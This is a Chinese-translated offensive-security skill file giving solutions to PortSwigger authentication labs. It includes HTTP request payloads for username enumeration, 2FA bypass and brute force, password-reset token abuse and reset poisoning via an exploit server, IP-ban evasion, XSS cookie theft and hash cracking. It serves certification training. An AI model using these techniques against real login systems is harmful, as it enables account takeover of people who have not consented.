---
name: Authentication — Complete Deep Dive
title: 身份认证 — 完整深入解析
description: 完整的 PortSwigger 深入解析，针对每一种实验环境变体给出精确的 Payload，包含零日技术
platforms: [all]
severity_hint: 按实际影响评估（原难度：advanced）
tags: [portswigger, deep-dive, exploitation, zero-day, lab-solutions]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/deep-dive-labs/authentication/SKILL.md
license: Apache-2.0（仓库 LICENSE）
author: 未署名（上游仓库）
---

# 身份认证 — 完整深入解析

> **深入解析实验手册** — 覆盖每一种 PortSwigger 实验环境变体的精确 Payload、
> 绕过技术与零日扩展。🟢 学徒 🟡 从业者 🔴 专家

## 使用场景
- BSCP 认证备考
- 真实世界的漏洞赏金狩猎
- 构建漏洞利用链
- 理解各类绕过技术

## 前置条件
- Burp Suite Professional
- Burp Collaborator / interactsh
- 已配置代理的浏览器


## 工作流程
### 阶段 1：侦察
- 识别输入向量、参数与应用行为。
### 阶段 2：漏洞利用
- 应用标准的实验环境 Payload。
### 阶段 3：零日升级
- 对过滤器进行模糊测试、绕过 WAF，并与其他漏洞进行串联。

## 实验环境作战手册

### 实验 1：用户名枚举的不同响应 🟢 学徒
使用 Burp Intruder 配合用户名字典。检查响应长度/内容差异：`Invalid username` 与 `Incorrect password`。
---

### 实验 2：双因素认证简单绕过 🟢 学徒
登录后跳过 `/login2`（双因素认证页面），直接导航到 `/my-account`。
---

### 实验 3：密码重置逻辑缺陷 🟢 学徒
```http
POST /forgot-password?temp-forgot-password-token=TOKEN HTTP/1.1

temp-forgot-password-token=TOKEN&username=carlos&new-password-1=hacked&new-password-2=hacked
```
将 `username` 改为受害者。Token 校验不检查用户归属。
---

### 实验 4：细微不同的响应 🟡 从业者
检查末尾的句点：`Invalid username or password` 与 `Invalid username or password.`
---

### 实验 5：响应时间 🟡 从业者
对于有效用户名，长密码会导致更长的响应时间（会计算 bcrypt 哈希）。使用 `X-Forwarded-For: 1.1.1.§1§` 绕过 IP 封禁。
---

### 实验 6：失效的暴力破解 IP 封禁 🟡 从业者
每尝试 2 次就用有效凭据登录一次，以重置 IP 计数器。替代方案：有效→攻击→有效→攻击。
---

### 实验 7：通过账户锁定进行用户名枚举 🟡 从业者
账户被锁定 = 账户存在。对每个用户名发送 5 次尝试。返回锁定响应 = 有效用户。
---

### 实验 8：双因素认证逻辑缺陷 🟡 从业者
```http
POST /login2 HTTP/1.1
Cookie: verify=carlos

mfa-code=§1234§
```
将 `verify` Cookie 改为受害者，对 4 位 MFA 验证码进行暴力破解。
---

### 实验 9：保持登录 Cookie 破解 🟡 从业者
Cookie = Base64(`username:MD5(password)`)。解码后破解 MD5 哈希。
---

### 实验 10：离线密码破解 🟡 从业者
通过 XSS 窃取 Cookie → 解码 Base64 → 使用 hashcat 离线破解 MD5 哈希。
---

### 实验 11：密码重置投毒中间件 🟡 从业者
```http
POST /forgot-password HTTP/1.1
X-Forwarded-Host: EXPLOIT-SERVER

username=carlos
```
发送给 carlos 的重置链接会使用你的主机 → 窃取重置 Token。
---

### 实验 12：通过修改密码进行暴力破解 🟡 从业者
密码修改功能对错误的当前密码与正确的当前密码会返回不同错误。通过该判定点暴力破解当前密码。
---

### 实验 13：单次请求携带多组凭据 🔴 专家
```json
{"username":"carlos","password":["123456","password","qwerty",...]}
```
发送密码数组 —— 服务器会在一次请求中尝试全部密码，从而绕过速率限制。
---

### 实验 14：双因素认证暴力破解 🔴 专家
Burp 中的宏：自动登录 → 自动获取双因素认证页面 → 暴力破解验证码 → 重复。设置会话处理规则以使用该宏。
---


## 蓝队检测
- 监控访问日志，寻找异常 Payload。
- 在适用处实施严格的输入校验与参数化查询。
- 创建能识别通用攻击模式的 WAF 规则。

## 零日研究
当标准技术失败时：
1. 识别过滤器/WAF
2. 使用 Burp Intruder 自定义字典进行模糊测试
3. 在 GitHub/Twitter 上搜索新的绕过方法
4. 与其他漏洞串联以实现升级
5. 尝试编码变体：URL、双重 URL、unicode、hex


## 关键概念
| 概念 | 描述 |
|---------|-------------|
| PortSwigger 向量 | 针对各类漏洞的标准化方法。 |
| Payload 编码 | 修改 Payload 以绕过基础的字符串匹配 WAF。 |


## 输出格式
```
漏洞深入解析报告
==============================
目标向量：[端点]
绕过技术：[绕过方法说明]
使用的 Payload：[Payload]
影响说明：[影响]
```

## 🔵 蓝队
- 部署健壮的 WAF 规则以检测异常。
- 监控日志，寻找异常的访问模式。

## 🛡️ 修复与缓解策略
- **输入验证：** 对所有输入进行净化并严格进行类型检查。
- **最小权限：** 约束各组件的执行边界。


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- [PortSwigger 实验环境](https://portswigger.net/web-security/all-labs)
- [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings)
- [HackTricks](https://book.hacktricks.xyz/)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/deep-dive-labs/authentication/SKILL.md)
> 作者：未署名（上游仓库）；许可证：Apache-2.0（仓库 LICENSE）
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
